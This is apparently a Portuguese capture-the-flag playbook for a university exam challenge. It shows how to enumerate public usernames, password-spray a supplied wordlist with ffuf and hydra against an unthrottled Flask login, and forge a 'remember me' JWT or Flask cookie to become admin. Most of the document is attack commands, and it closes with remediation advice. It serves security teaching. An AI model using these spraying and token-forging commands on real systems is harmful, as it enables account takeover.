# mt5 — Dinastia HR: equipa pública (usernames) + wordlist dada → spray sem lockout → cookie "remember me"

> Playbook reconstruído a partir do segundo write-up (não chegou à flag: o `ffuf` estava a fuzzar o
> sítio errado). Confirmado: usernames e formato de e-mail públicos antes do login, wordlist dada
> ([wordlist.txt](wordlist.txt)), `/reset` genérico ([log](../evidence/logs/mt5-hr.md),
> [screenshot](../evidence/screenshots/mt5-team-cards.png)). O resto segue os CWEs.

| | |
|---|---|
| Tipo | broken auth / enumeração |
| Alvo | `http://mt5.chal.deti:8080` (gunicorn, Flask) |
| CWEs dados | CWE-203, CWE-307, CWE-347, CWE-613, CWE-798 |
| Dificuldade | ? |
| Flag | não obtida |
| Dado com o chall | [wordlist.txt](wordlist.txt) — 60 passwords ("dinastia.pt payroll/HR combo", sem e-mails) |

## TL;DR (para o exame)

A página de login mostra "Meet the team" com `data-username` de toda a gente (`admin`,
`jfernandes`, `mcosta`, `rtavares`, `asilva`, `pmoreira`, `lgoncalves`, `cferreira`, `rsousa`) e o
formato `first.last@dinastia.pt`. O login aceita username **ou** e-mail e não bloqueia (CWE-307) →
**spray** da wordlist por todos os utilizadores (≈ 9 × 60 pedidos, POST no corpo). Já dentro: o
cookie "Remember me for 30 days" (CWE-613) e a verificação de assinatura (CWE-347) são o caminho
para virar `admin`; CWE-798 = há uma credencial fixa algures (JS, HTML, wordlist).

## Como reconhecer

- Wordlist entregue com o chall + lista de utilizadores pública = é para fazer **brute force /
  spray**, não para adivinhar.
- CWE-307 = sem limite de tentativas. CWE-203 = alguma diferença observável (texto, tamanho,
  **tempo**, e-mail vs username) diz quem existe ou quando acertaste.
- CWE-613 + "Remember me for 30 days" = token de sessão longo/que não expira. CWE-347 = a
  assinatura desse token (JWT/Flask/…) não é verificada como deve ser → forjar.
- CWE-798 = credencial fixa no código: ver `/static/app.js`, comentários, a própria wordlist.

## Como confirmar (é vulnerável?)

| Envia | Vês | Conclusão |
|---|---|---|
| `curl -s $T/ \| grep -o 'data-username="[^"]*"'` | 9 usernames | enumeração pré-login (CWE-200) |
| login `admin` / `x` vs `zzzz` / `x` | mesma mensagem? comparar **tamanho** (`-w '%{size_download}'`) e **tempo** (`-w '%{time_total}'`) | diferença = CWE-203 (o colega só comparou o texto) |
| login `admin` vs `marcia.dinastia@dinastia.pt` | igual/diferente | os dois identificadores funcionam |
| 30 logins errados seguidos | nunca muda para "locked"/429 | sem lockout → CWE-307 confirmado |
| login certo com `remember=1` | um cookie extra (`remember=…`/JWT) com `Max-Age`/`Expires` de 30 dias | CWE-613 → próximo passo |
| esse cookie com o payload mudado (username → `admin`) e a assinatura velha / `alg: none` | entra como admin | CWE-347 confirmado |
| `/reset` sem e-mail | "If that address is in our directory…" | genérico (não enumera); token de reset por testar |

## Passo a passo

### 1. Utilizadores e e-mails
```bash
export T=http://mt5.chal.deti:8080
curl -s $T/ | grep -o 'data-username="[^"]*"' | cut -d'"' -f2 > users.txt      # admin jfernandes mcosta …
curl -s $T/ | grep -o '<div class="who">[^<]*' | cut -d'>' -f2                 # nomes → first.last@dinastia.pt
curl -s $T/static/app.js | grep -iE 'pass|user|token|secret|admin'             # CWE-798
grep -v '^#' challenges/midterm-2026/mt5-hr/wordlist.txt > pw.txt              # tirar as linhas de comentário
```

### 2. Spray (POST no corpo — foi aqui que o colega falhou)
Como montar o comando passo a passo: [ffuf → Fuzzing a POST body](../../../tools/ffuf.md#fuzzing-a-post-body-login-forms-step-by-step).
```bash
# ver primeiro a resposta de um login errado (texto e tamanho) para saber o que filtrar
curl -s -d 'username=admin&password=x' $T/login | grep -i -E 'invalid|incorrect|error'

ffuf -u $T/login -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
     -d 'username=USER&password=PASS' -w users.txt:USER -w pw.txt:PASS -mode clusterbomb \
     -fr 'Invalid|invalid' -mc all                       # sucesso = 302 / outro tamanho
hydra -L users.txt -P pw.txt -s 8080 mt5.chal.deti http-post-form '/login:username=^USER^&password=^PASS^:F=nvalid'
```
Se o servidor responder sempre 200 com o mesmo tamanho, usar o tempo (CWE-203):
`-mt '>500'` no ffuf, ou comparar `time_total` com `curl` para um utilizador real vs inventado.
Também experimentar os e-mails (`first.last@dinastia.pt`) como username.

### 3. Já dentro: o cookie "remember me"
```bash
curl -si -c j -d 'username=<u>&password=<p>&remember=1' $T/login | grep -i set-cookie
```
- `eyJ…` com 2 pontos = **JWT** → [jwt](../../../03-auth/jwt.md): `alg:none`, segredo fraco
  (`hashcat -m 16500`), assinatura ignorada (mudar `sub`/`username` para `admin` e manter a
  assinatura).
- `.eJ…` / `eyJ….XXXX.sig` = **Flask** → `flask-unsign --decode`; segredo fraco →
  `flask-unsign --unsign --wordlist wordlists/secrets/flask-secret-keys.txt`.
- valor simples (`admin:1700000000`, base64, hash) → ver se a assinatura é verificada: mudar o
  utilizador e reenviar.
- 30 dias / sem expiração (CWE-613): um token velho continua válido → serve para replay.

### 4. Reset de password (se o spray não der nada)
Pedir reset para um utilizador real e analisar o token/link (previsível? reutilizável? "válido até
à meia-noite" = baseado na data?) → [password-reset](../../../03-auth/password-reset.md),
[predictable-tokens](../../../03-auth/predictable-tokens.md).

## Payload / exploit final (provável)

```bash
ffuf -u http://mt5.chal.deti:8080/login -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
     -d 'username=USER&password=PASS' -w users.txt:USER -w pw.txt:PASS -mode clusterbomb -fr 'nvalid'
# → user:pass → entrar com remember=1 → forjar o cookie para admin → página do admin com a flag
```

## Porque funciona

A app publica todos os identificadores de login antes de autenticar, não limita tentativas, e as
passwords estão numa fuga pública (a wordlist). O token "lembrar-me" dura 30 dias e a sua
assinatura não é verificada corretamente, por isso uma conta qualquer chega para virar admin.

## Correção

Rate-limit/lockout/MFA no login; não expor `data-username` nem o formato dos e-mails antes do
login; tokens "remember me" aleatórios, guardados e revogáveis no servidor, com expiração curta;
verificar sempre a assinatura com algoritmo fixo; nada de credenciais no código.

## Becos sem saída / notas

- O colega tentou `ffuf` a fuzzar um parâmetro do URL; o login é `POST /login` com
  `username`/`password` no **corpo** → zero tentativas reais. Ver o pedido em F12 → Network antes de
  montar o comando ([tools/ffuf](../../../tools/ffuf.md), [tools/hydra](../../../tools/hydra.md)).
- As mensagens de erro pareciam iguais para todos — o CWE-203 pode estar no **tempo** ou no
  tamanho, não testados.

## Notas relacionadas

- [user-enumeration](../../../03-auth/user-enumeration.md) · [brute-force](../../../03-auth/brute-force.md) · [jwt](../../../03-auth/jwt.md) · [client-side-trust](../../../03-auth/client-side-trust.md)
- paths: [auth-login §4–5](../../../paths/auth-login.md#4-who-exists-user-enumeration-cwe-204) · [auth-escalate §1](../../../paths/auth-escalate.md#1-what-carries-your-identity-decode-before-you-touch)
